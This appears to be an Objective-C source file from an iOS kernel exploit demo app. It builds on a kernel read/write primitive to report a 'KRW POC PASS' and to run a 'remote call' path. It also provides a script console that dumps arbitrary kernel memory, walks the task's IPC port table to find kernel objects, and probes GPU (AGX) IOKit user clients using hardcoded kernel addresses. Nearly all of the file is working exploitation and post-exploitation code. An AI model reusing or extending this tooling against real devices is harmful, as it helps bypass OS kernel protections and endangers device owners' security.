#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>
#import <mach/mach.h>
#import <stdlib.h>
#import <string.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <stdio.h>
#import <dispatch/dispatch.h>
#include <sys/sysctl.h>
#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>

static void DemoLog(NSString* line) {
    NSLog(@"[Demo] %{public}@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}

#pragma mark - ROOT (KRW script console)

// One binary, many experiments: the ROOT button executes the script typed in
// the editor (see content_view.swift). Every line is one command; `@addr`
// means addr + kernel slide.
//
//   note <text>            echo text
//   slide                  print slide and kernel base
//   set <name> <addr> [off]  read qword at addr+off into variable $name
//   q <addr> [n<=64]       print n 64-bit words as hex values (default 1)
//   r <addr> <len>         hex dump (len <= 0x800)
//   s <addr> <len>         ascii dump (len <= 0x80)
//   hop <addr> <n>         for n qwords: if value looks like 0xfffffff...,
//                          print it and hex dump 0x40 bytes there
//   ma <count> <size>      Metal: print device name, allocate and keep count
//                          buffers of size bytes
//   mq                     Metal: create and keep a command queue (forces the
//                          GPU user client to open if allocation did not)
//   mf                     Metal: release every kept buffer
//   agx [service]          try IOServiceOpen type 0..4 on GPU services; on
//                          success resolve ipc_port + kernel object via the
//                          task IPC table, print both addresses and qword
//                          dumps (port 0x100, object 0x140) -> $agxport $agxobj
//   iosvc                  list IORegistry service names matching gpu/agx/accel
//   layout                 print the resolved layout (self task, va bits)
//   ports <max<=0x4000>    walk the task IPC table, print live ports + kobjects
//   agxports <max<=0x4000> only ports whose kobject vtable lies in the AGXG15P
//                          __DATA_CONST.__const range (GPU user client)
//   vtports <max<=0x4000>  only ports whose first qword looks like a kernel
//                          pointer (low 32 bits >= 0x40000000), AGX flagged
//   sleep <ms>             wait (ms <= 10000)
//
// Address tokens: 0x... absolute, @0x... adds the kernel slide, $name is a
// variable stored by `set`. Reads only. No kernel writes.

static NSMutableArray* gRootMetalBuffers;
static id<MTLDevice> gRootMetalDevice;
static id<MTLCommandQueue> gRootMetalQueue;

static uint64_t RootReadK64(uint64_t address) {
    uint64_t value = 0;
    if (krw_kreadbuf(address, &value, sizeof(value)) != KRWStatusOK) return 0;
    return value;
}

static void RootEmitHex(void (^emit)(NSString*), NSString* tag, uint64_t address, size_t length) {
    uint8_t bytes[0x40];
    for (size_t off = 0; off < length; off += sizeof(bytes)) {
        size_t chunk = length - off;
        if (chunk > sizeof(bytes)) chunk = sizeof(bytes);
        if (krw_kreadbuf(address + off, bytes, chunk) != KRWStatusOK) {
            emit([NSString stringWithFormat:@"%@+%#zx unreadable at %#llx", tag, off, address + off]);
            return;
        }
        NSMutableString* line = [NSMutableString stringWithFormat:@"%@+%#zx:", tag, off];
        for (size_t i = 0; i < chunk; ++i) {
            [line appendFormat:@"%@%02x", (i % 8 == 0) ? @" " : @"", bytes[i]];
        }
        emit(line);
    }
}

static void RootEmitAscii(void (^emit)(NSString*), NSString* tag, uint64_t address, size_t length) {
    uint8_t bytes[0x80];
    if (length > sizeof(bytes)) length = sizeof(bytes);
    if (krw_kreadbuf(address, bytes, length) != KRWStatusOK) {
        emit([NSString stringWithFormat:@"%@ unreadable at %#llx", tag, address]);
        return;
    }
    NSMutableString* line = [NSMutableString stringWithFormat:@"%@ %#llx: ", tag, address];
    for (size_t i = 0; i < length; ++i) {
        uint8_t c = bytes[i];
        [line appendFormat:@"%c", (c >= 0x20 && c < 0x7f) ? (char)c : '.'];
    }
    emit(line);
}

// Prints qwords as unsigned 64-bit values (little-endian), one per line, so
// kernel pointers with PAC bits are easy to read back without byte-swapping.
static void RootQwordDump(void (^emit)(NSString*), NSString* tag, uint64_t address, size_t qwords) {
    for (size_t i = 0; i < qwords; ++i) {
        uint64_t value = 0;
        if (krw_kreadbuf(address + i * 8, &value, sizeof(value)) != KRWStatusOK) {
            emit([NSString stringWithFormat:@"%@+%#05zx unreadable at %#llx", tag, i * 8, address + i * 8]);
            return;
        }
        emit([NSString stringWithFormat:@"%@+%#05zx: %#018llx", tag, i * 8, value]);
    }
}

static void RootPeekPointers(void (^emit)(NSString*), NSString* tag, uint64_t address, size_t qwords) {
    for (size_t i = 0; i < qwords; ++i) {
        uint64_t value = RootReadK64(address + i * 8);
        if ((value >> 40) != 0xffffffULL) continue;   // 0xfffffff... kernel VA only
        emit([NSString stringWithFormat:@"%@[%zu] ptr=%#llx", tag, i, value]);
        RootEmitHex(emit, [NSString stringWithFormat:@"%@_%zu", tag, i], value, 0x40);
    }
}

static NSMutableDictionary<NSString*, NSNumber*>* gRootVars;
static io_connect_t gRootAgxConnection;

// Opens an IOKit user client for the GPU accelerator and resolves its kernel
// object through the current task's IPC table. Prints the object address and
// hex dumps the first 0x400 bytes; the address is stored in $agxobj.
static void RootAgxProbe(NSArray<NSString*>* toks, void (^emit)(NSString*)) {
    if (!gRootAgxConnection) {
        NSArray<NSString*>* names = toks.count >= 2 ? @[toks[1]] : @[@"AGXAcceleratorG15P_B0", @"IOAcceleratorES", @"AGXAccelerator", @"IOGPUDevice", @"IOGPUDeviceUserClient"];
        for (NSString* name in names) {
            io_service_t service = IOServiceGetMatchingService(0, IOServiceMatching(name.UTF8String));
            if (!service) { emit([NSString stringWithFormat:@"agx match %@: none", name]); continue; }
            for (uint32_t type = 0; type <= 4; ++type) {
                io_connect_t conn = 0;
                kern_return_t kr = IOServiceOpen(service, mach_task_self(), type, &conn);
                if (kr == KERN_SUCCESS) {
                    gRootAgxConnection = conn;
                    emit([NSString stringWithFormat:@"agx open %@ type=%u conn=%#x", name, type, (unsigned)conn]);
                    break;
                }
                emit([NSString stringWithFormat:@"agx open %@ type=%u: kr=%#x", name, type, kr]);
            }
            IOObjectRelease(service);
            if (gRootAgxConnection) break;
        }
    }
    if (!gRootAgxConnection) { emit(@"agx: no connection"); return; }
    const RCDemoLayout* layout = RCDemoCurrentLayout();
    if (!layout) { emit(@"agx: layout not ready"); return; }
    uint64_t port = 0, object = 0;
    if (!RCDemoResolvePortObject(layout->self_task, gRootAgxConnection, &port, &object)) {
        emit(@"agx: port kobject resolve failed");
        return;
    }
    if (!gRootVars) gRootVars = [NSMutableDictionary dictionary];
    gRootVars[@"agxobj"] = @(object);
    gRootVars[@"agxport"] = @(port);
    uint64_t vtRaw = 0;
    if (krw_kreadbuf(object, &vtRaw, sizeof(vtRaw)) != KRWStatusOK) vtRaw = 0;
    uint64_t vtCanon = RCDemoPointerForAccess(vtRaw);
    KRWInfo info = krw_info();
    uint32_t agxLo = (uint32_t)((0xfffffff007c86980ULL + info.kernelSlide) & 0xffffffffULL);
    uint32_t agxHi = (uint32_t)((0xfffffff007c92f70ULL + info.kernelSlide) & 0xffffffffULL);
    uint32_t vtLo = (uint32_t)(vtCanon & 0xffffffffULL);
    BOOL inAgx = (vtCanon != 0 && vtLo >= agxLo && vtLo < agxHi);
    emit([NSString stringWithFormat:@"agx conn=%#x port=%#llx object=%#llx (vars $agxport $agxobj)", (unsigned)gRootAgxConnection, port, object]);
    emit([NSString stringWithFormat:@"agx vtable raw=%#llx canon=%#llx agxRange=%s", vtRaw, vtCanon, inAgx ? "YES" : "NO"]);
    emit(@"=== agxport (ipc_port) ===");
    RootQwordDump(emit, @"agxport", port, 0x20);
    emit(@"=== agxobj (ipc_port kobject) ===");
    RootQwordDump(emit, @"agxobj", object, 0x28);
}

static void RootListServices(void (^emit)(NSString*)) {
    io_iterator_t iterator = 0;
    kern_return_t kr = IOServiceGetMatchingServices(0, IOServiceMatching("IOService"), &iterator);
    if (kr != KERN_SUCCESS) { emit([NSString stringWithFormat:@"iosvc: kr=%#x", kr]); return; }
    io_service_t service = 0;
    int total = 0, shown = 0;
    while ((service = IOIteratorNext(iterator)) != 0) {
        io_name_t name = {0};
        if (IORegistryEntryGetName(service, name) == KERN_SUCCESS && name[0]) {
            ++total;
            NSString* s = [NSString stringWithUTF8String:name];
            NSString* low = s.lowercaseString;
            if ([low containsString:@"gpu"] || [low containsString:@"agx"] || [low containsString:@"accel"]) {
                if (shown < 60) { emit([NSString stringWithFormat:@"svc %s", name]); ++shown; }
            }
        }
        IOObjectRelease(service);
    }
    IOObjectRelease(iterator);
    emit([NSString stringWithFormat:@"iosvc: total=%d shown=%d", total, shown]);
}

// A pointer is only safe to read through the socket carrier when it lies in
// the kernel image (0xfffffff0...) or in the zone allocator map
// (0xffffffdc...-0xffffffe4...). The loose 39-bit canonical check also
// accepts 0xffffffc0..0xffffffdb, and recv() on such an address panics in
// copy_validate_kernel_addr.
static BOOL RootSafeKernelAddress(uint64_t value) {
    return value >= 0xfffffff000000000ULL || (value >= 0xffffffdc00000000ULL && value < 0xffffffe400000000ULL);
}

// Walks the current task's IPC entry table and prints every live port with
// its kernel object and first qword (vtable). Finds ports that Metal opened
// earlier without calling IOServiceOpen again. Reads entries directly so a
// zeroed entry is not confused with an unreadable page: eight consecutive
// unreadable entries mean the table ended.
static void RootIpcPorts(uint64_t maxIndex, void (^emit)(NSString*)) {
    const RCDemoLayout* layout = RCDemoCurrentLayout();
    if (!layout) { emit(@"ports: layout not ready"); return; }
    uint64_t table = 0;
    if (!RCDemoResolveIPCTable(layout->self_task, &table)) { emit(@"ports: ipc table unresolved"); return; }
    emit([NSString stringWithFormat:@"ports table=%#llx max=%#llx", table, maxIndex]);
    uint64_t shown = 0, skipped = 0, unreadable = 0;
    for (uint64_t i = 0; i < maxIndex; ++i) {
        uint64_t raw = 0;
        if (krw_kreadbuf(table + i * RCIPCEntrySize, &raw, sizeof(raw)) != KRWStatusOK) {
            if (++unreadable >= 8) { emit([NSString stringWithFormat:@"ports: stopped at %#llx (%llu unreadable entries)", i, unreadable]); break; }
            continue;
        }
        unreadable = 0;
        if (raw == 0) continue;
        uint64_t port = RCDemoPointerForAccess(raw);
        if (!RCDemoKernelPointer(port) || !RootSafeKernelAddress(port)) { ++skipped; continue; }
        uint64_t rawObject = 0;
        if (krw_kreadbuf(port + RCIPCPortKobjectOffset, &rawObject, sizeof(rawObject)) != KRWStatusOK) { ++skipped; continue; }
        uint64_t object = RCDemoPointerForAccess(rawObject);
        if (!RCDemoKernelPointer(object) || !RootSafeKernelAddress(object)) { ++skipped; continue; }
        uint64_t vt = 0;
        if (krw_kreadbuf(object, &vt, sizeof(vt)) != KRWStatusOK) { ++skipped; continue; }
        emit([NSString stringWithFormat:@"ipc[%#llx] port=%#llx kobj=%#llx vt=%#llx", i, port, object, vt]);
        if (++shown >= 200) { emit(@"ports: output capped at 200"); break; }
    }
    emit([NSString stringWithFormat:@"ports: %llu live, %llu skipped", shown, skipped]);
}

// Filtered IPC table walk. The plain `ports` command stops printing after
// 200 rows, and after Metal initialises the table holds far more live ports
// than that, so the GPU user client gets cut off. This walk always covers the
// whole table and only prints interesting kobjects:
//   mode 1 (agxports): vtable low 32 bits inside the AGXG15P kext
//     __DATA_CONST.__const runtime range -> vtable candidates of that kext.
//   mode 2 (vtports): any kobject whose first qword has low 32 bits
//     >= 0x40000000 (kernel pointers and PAC-signed pointers; low magic
//     values such as 0x220000a5 / 0x400000205 are skipped). AGX hits are
//     flagged with " AGX".
static void RootIpcScanFiltered(uint64_t maxIndex, int mode, void (^emit)(NSString*)) {
    const RCDemoLayout* layout = RCDemoCurrentLayout();
    if (!layout) { emit(@"scan: layout not ready"); return; }
    uint64_t table = 0;
    if (!RCDemoResolveIPCTable(layout->self_task, &table)) { emit(@"scan: ipc table unresolved"); return; }
    KRWInfo info = krw_info();
    uint64_t agxLo = (0xfffffff007c86980ULL + info.kernelSlide) & 0xffffffffULL;
    uint64_t agxHi = (0xfffffff007c92f70ULL + info.kernelSlide) & 0xffffffffULL;
    emit([NSString stringWithFormat:@"scan table=%#llx max=%#llx mode=%d agxLo=%#llx agxHi=%#llx",
          table, maxIndex, mode, agxLo, agxHi]);
    uint64_t live = 0, skipped = 0, hits = 0, agxHits = 0, unreadable = 0;
    const uint64_t cap = (mode == 1) ? 40 : 120;
    for (uint64_t i = 0; i < maxIndex; ++i) {
        uint64_t raw = 0;
        if (krw_kreadbuf(table + i * RCIPCEntrySize, &raw, sizeof(raw)) != KRWStatusOK) {
            if (++unreadable >= 8) { emit([NSString stringWithFormat:@"scan: stopped at %#llx (%llu unreadable entries)", i, unreadable]); break; }
            continue;
        }
        unreadable = 0;
        if (raw == 0) continue;
        uint64_t port = RCDemoPointerForAccess(raw);
        if (!RCDemoKernelPointer(port) || !RootSafeKernelAddress(port)) { ++skipped; continue; }
        uint64_t rawObject = 0;
        if (krw_kreadbuf(port + RCIPCPortKobjectOffset, &rawObject, sizeof(rawObject)) != KRWStatusOK) { ++skipped; continue; }
        uint64_t object = RCDemoPointerForAccess(rawObject);
        if (!RCDemoKernelPointer(object) || !RootSafeKernelAddress(object)) { ++skipped; continue; }
        uint64_t vt = 0;
        if (krw_kreadbuf(object, &vt, sizeof(vt)) != KRWStatusOK) { ++skipped; continue; }
        ++live;
        uint32_t lo = (uint32_t)(vt & 0xffffffffULL);
        BOOL isAgx = (vt != 0 && lo >= agxLo && lo < agxHi);
        if (isAgx) ++agxHits;
        BOOL match = (mode == 1) ? isAgx : (vt != 0 && lo >= 0x40000000ULL);
        if (!match) continue;
        ++hits;
        if (hits <= cap) {
            emit([NSString stringWithFormat:@"%@[%#llx] port=%#llx kobj=%#llx vt=%#llx%@",
                  mode == 1 ? @"agxp" : @"vtp", i, port, object, vt, isAgx ? @" AGX" : @""]);
        }
    }
    emit([NSString stringWithFormat:@"scan: %llu live, %llu skipped, %llu hits, %llu agx, capped=%s",
          live, skipped, hits, agxHits, hits > cap ? "yes" : "no"]);
}

// Address tokens: 0x... is absolute; @0x... adds the kernel slide;
// $name is a value previously stored with `set`.
static BOOL RootParseU64(NSString* token, uint64_t slide, uint64_t* out) {
    if (token.length == 0) return NO;
    const char* s = token.UTF8String;
    if (s[0] == '$') {
        NSNumber* stored = gRootVars[[token substringFromIndex:1].lowercaseString];
        if (!stored) return NO;
        *out = stored.unsignedLongLongValue;
        return YES;
    }
    uint64_t extra = 0;
    if (s[0] == '@') { extra = slide; s++; }
    if (s[0] == 0) return NO;
    char* end = NULL;
    unsigned long long v = strtoull(s, &end, 0);
    if (end == s || *end != 0) return NO;
    *out = (uint64_t)v + extra;
    return YES;
}

static void RootExecLine(NSString* rawLine, uint64_t slide, void (^emit)(NSString*)) {
    NSString* line = [rawLine stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceAndNewlineCharacterSet]];
    if (line.length == 0 || [line hasPrefix:@"#"] || [line hasPrefix:@"//"]) return;
    if ([line hasPrefix:@"note "]) {
        emit([line substringFromIndex:5]);
        return;
    }
    NSArray<NSString*>* parts = [line componentsSeparatedByCharactersInSet:[NSCharacterSet whitespaceCharacterSet]];
    NSMutableArray<NSString*>* toks = [NSMutableArray array];
    for (NSString* p in parts) if (p.length) [toks addObject:p];
    if (toks.count == 0) return;
    NSString* cmd = toks[0].lowercaseString;

    if ([cmd isEqualToString:@"slide"]) {
        KRWInfo info = krw_info();
        emit([NSString stringWithFormat:@"slide=%#llx kernelBase=%#llx", info.kernelSlide, info.kernelBase]);
    } else if ([cmd isEqualToString:@"q"] && toks.count >= 2) {
        uint64_t addr = 0, count = 1;
        if (!RootParseU64(toks[1], slide, &addr)) { emit([NSString stringWithFormat:@"bad address: %@", toks[1]]); return; }
        if (toks.count >= 3 && !RootParseU64(toks[2], 0, &count)) { emit([NSString stringWithFormat:@"bad count: %@", toks[2]]); return; }
        if (count == 0 || count > 64) { emit(@"usage: q <addr> [count<=64]"); return; }
        for (uint64_t i = 0; i < count; ++i) {
            uint64_t value = 0;
            if (krw_kreadbuf(addr + i * 8, &value, sizeof(value)) != KRWStatusOK) {
                emit([NSString stringWithFormat:@"q[%llu] %#llx unreadable", i, addr + i * 8]);
                break;
            }
            emit([NSString stringWithFormat:@"q[%llu] %#llx = %#018llx", i, addr + i * 8, value]);
        }
    } else if ([cmd isEqualToString:@"r"] && toks.count >= 3) {
        uint64_t addr = 0, len = 0;
        if (!RootParseU64(toks[1], slide, &addr) || !RootParseU64(toks[2], 0, &len) || len == 0 || len > 0x800) {
            emit(@"usage: r <addr> <len<=0x800>");
            return;
        }
        emit([NSString stringWithFormat:@"r %#llx len=%#llx", addr, len]);
        RootEmitHex(emit, @"r", addr, (size_t)len);
    } else if ([cmd isEqualToString:@"s"] && toks.count >= 3) {
        uint64_t addr = 0, len = 0;
        if (!RootParseU64(toks[1], slide, &addr) || !RootParseU64(toks[2], 0, &len) || len == 0 || len > 0x80) {
            emit(@"usage: s <addr> <len<=0x80>");
            return;
        }
        RootEmitAscii(emit, @"s", addr, (size_t)len);
    } else if ([cmd isEqualToString:@"hop"] && toks.count >= 3) {
        uint64_t addr = 0, n = 0;
        if (!RootParseU64(toks[1], slide, &addr) || !RootParseU64(toks[2], 0, &n) || n == 0 || n > 64) {
            emit(@"usage: hop <addr> <n<=64>");
            return;
        }
        RootPeekPointers(emit, @"hop", addr, (size_t)n);
    } else if ([cmd isEqualToString:@"ma"] && toks.count >= 3) {
        uint64_t count = 0, size = 0;
        if (!RootParseU64(toks[1], 0, &count) || !RootParseU64(toks[2], 0, &size) || count == 0 || count > 256 || size == 0 || size > (16ULL << 20)) {
            emit(@"usage: ma <count<=256> <size<=16MB>");
            return;
        }
        if (!gRootMetalDevice) gRootMetalDevice = MTLCreateSystemDefaultDevice();
        if (!gRootMetalDevice) { emit(@"no metal device"); return; }
        emit([NSString stringWithFormat:@"metal device: %@ regid=%llu", gRootMetalDevice.name, (unsigned long long)gRootMetalDevice.registryID]);
        if (!gRootMetalBuffers) gRootMetalBuffers = [NSMutableArray array];
        for (uint64_t i = 0; i < count; ++i) {
            id<MTLBuffer> buffer = [gRootMetalDevice newBufferWithLength:(NSUInteger)size options:MTLResourceStorageModeShared];
            if (buffer) [gRootMetalBuffers addObject:buffer];
        }
        emit([NSString stringWithFormat:@"metal alloc %llu x %llu bytes, live=%lu", count, size, (unsigned long)gRootMetalBuffers.count]);
    } else if ([cmd isEqualToString:@"mq"]) {
        if (!gRootMetalDevice) gRootMetalDevice = MTLCreateSystemDefaultDevice();
        if (!gRootMetalDevice) { emit(@"no metal device"); return; }
        if (!gRootMetalQueue) gRootMetalQueue = [gRootMetalDevice newCommandQueue];
        emit(gRootMetalQueue ? @"metal queue created" : @"metal queue nil");
    } else if ([cmd isEqualToString:@"mf"]) {
        NSUInteger n = gRootMetalBuffers.count;
        [gRootMetalBuffers removeAllObjects];
        emit([NSString stringWithFormat:@"metal freed %lu buffers", (unsigned long)n]);
    } else if ([cmd isEqualToString:@"set"] && toks.count >= 3) {
        uint64_t addr = 0, off = 0;
        if (!RootParseU64(toks[2], slide, &addr)) { emit(@"usage: set <name> <addr> [off]"); return; }
        if (toks.count >= 4 && !RootParseU64(toks[3], 0, &off)) { emit(@"bad offset"); return; }
        uint64_t value = 0;
        if (krw_kreadbuf(addr + off, &value, sizeof(value)) != KRWStatusOK) {
            emit([NSString stringWithFormat:@"set %@ unreadable at %#llx", toks[1], addr + off]);
            return;
        }
        if (!gRootVars) gRootVars = [NSMutableDictionary dictionary];
        NSString* name = toks[1].lowercaseString;
        gRootVars[name] = @(value);
        emit([NSString stringWithFormat:@"set %@ = %#llx (from %#llx)", name, value, addr + off]);
    } else if ([cmd isEqualToString:@"agx"]) {
        RootAgxProbe(toks, emit);
    } else if ([cmd isEqualToString:@"iosvc"]) {
        RootListServices(emit);
    } else if ([cmd isEqualToString:@"layout"]) {
        const RCDemoLayout* layout = RCDemoCurrentLayout();
        if (!layout) { emit(@"layout not ready"); return; }
        emit([NSString stringWithFormat:@"layout task=%#llx va_bits=%u", layout->self_task, layout->kernel_va_bits]);
    } else if ([cmd isEqualToString:@"ports"] && toks.count >= 2) {
        uint64_t maxIndex = 0;
        if (!RootParseU64(toks[1], 0, &maxIndex) || maxIndex == 0 || maxIndex > 0x4000) { emit(@"usage: ports <max<=0x4000>"); return; }
        RootIpcPorts(maxIndex, emit);
    } else if (([cmd isEqualToString:@"agxports"] || [cmd isEqualToString:@"vtports"]) && toks.count >= 2) {
        uint64_t maxIndex = 0;
        if (!RootParseU64(toks[1], 0, &maxIndex) || maxIndex == 0 || maxIndex > 0x4000) { emit(@"usage: agxports|vtports <max<=0x4000>"); return; }
        RootIpcScanFiltered(maxIndex, [cmd isEqualToString:@"agxports"] ? 1 : 2, emit);
    } else if ([cmd isEqualToString:@"sleep"] && toks.count >= 2) {
        uint64_t ms = 0;
        if (!RootParseU64(toks[1], 0, &ms) || ms > 10000) { emit(@"usage: sleep <ms<=10000>"); return; }
        usleep((useconds_t)(ms * 1000));
    } else {
        emit([NSString stringWithFormat:@"unknown: %@", line]);
    }
}

void RootRunScript(NSString* script, void (^log)(NSString*), void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    void (^emit)(NSString*) = [^(NSString* line) {
        NSLog(@"[Root] %{public}@", line);
        if (log) log(line);
    } copy];
    NSString* text = [script copy];
    if (text.length == 0) text = @"q @0xfffffff00ad6a528\nq @0xfffffff00ad6a530\n";
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      NSString* build = [[NSBundle mainBundle] objectForInfoDictionaryKey:@"CFBundleVersion"] ?: @"?";
      emit([NSString stringWithFormat:@"start: KRW console build %@", build]);
      int status = krw_init(^(NSString* line) { emit(line); });
      if (status != KRWStatusOK) {
          emit([NSString stringWithFormat:@"krw_init failed (%d): %@", status, krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      uint64_t slide = info.kernelSlide;
      emit([NSString stringWithFormat:@"slide=%#llx kernelBase=%#llx", slide, info.kernelBase]);
      NSString* layoutError = nil;
      if (RCDemoResolveTarget(&layoutError)) {
          emit(@"layout ready");
      } else {
          emit([NSString stringWithFormat:@"layout resolve failed: %@", layoutError ?: @"unknown"]);
      }
      NSArray<NSString*>* lines = [text componentsSeparatedByCharactersInSet:[NSCharacterSet newlineCharacterSet]];
      emit([NSString stringWithFormat:@"script lines=%lu", (unsigned long)lines.count]);
      for (NSString* line in lines) RootExecLine(line, slide, emit);
      if (gRootMetalBuffers.count) {
          [gRootMetalBuffers removeAllObjects];
          emit(@"metal buffers auto-freed at end");
      }
      if (gRootAgxConnection) {
          IOServiceClose(gRootAgxConnection);
          gRootAgxConnection = 0;
          emit(@"agx closed");
      }
      krw_deinit();
      finish(YES);
    });
}

void RootRun(void (^log)(NSString*), void (^completion)(BOOL)) {
    RootRunScript(nil, log, completion);
}
